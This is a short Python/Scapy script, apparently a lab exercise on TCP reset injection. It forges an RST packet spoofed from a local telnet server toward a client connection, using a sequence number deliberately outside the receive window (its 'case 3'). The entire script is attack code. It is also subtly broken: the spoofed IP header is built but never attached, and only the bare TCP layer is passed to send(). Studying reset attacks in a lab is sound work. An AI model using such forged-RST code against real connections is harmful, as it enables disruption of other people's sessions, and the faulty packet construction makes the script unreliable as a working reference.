from scapy.all import *

target_ip = "127.0.0.1"
target_port = 23
client_ip = "127.0.0.1"
client_port = 1363      
correct_seq = 177      
window_size = 65519   

print("="*50)
print(f"服务器: {target_ip}:{target_port}")
print(f"客户端: {client_ip}:{client_port}")
print(f"正确序列号: {correct_seq}")
print(f"窗口大小: {window_size}")
print("="*50)

# 情况3：差值 > 窗口大小
seq_attack = correct_seq + window_size + 5000
print(f"\n发送 RST 包，序列号 = {seq_attack}")
print(f"差值 = {seq_attack - correct_seq}，大于窗口大小 {window_size}")
print(f"差值超出窗口 { (seq_attack - correct_seq) - window_size }")

ip = IP(src=target_ip, dst=client_ip)
rst_pkt = TCP(sport=target_port, dport=client_port, flags="R", seq=seq_attack)
send(rst_pkt, verbose=True)
print("\nRST 包已发送！")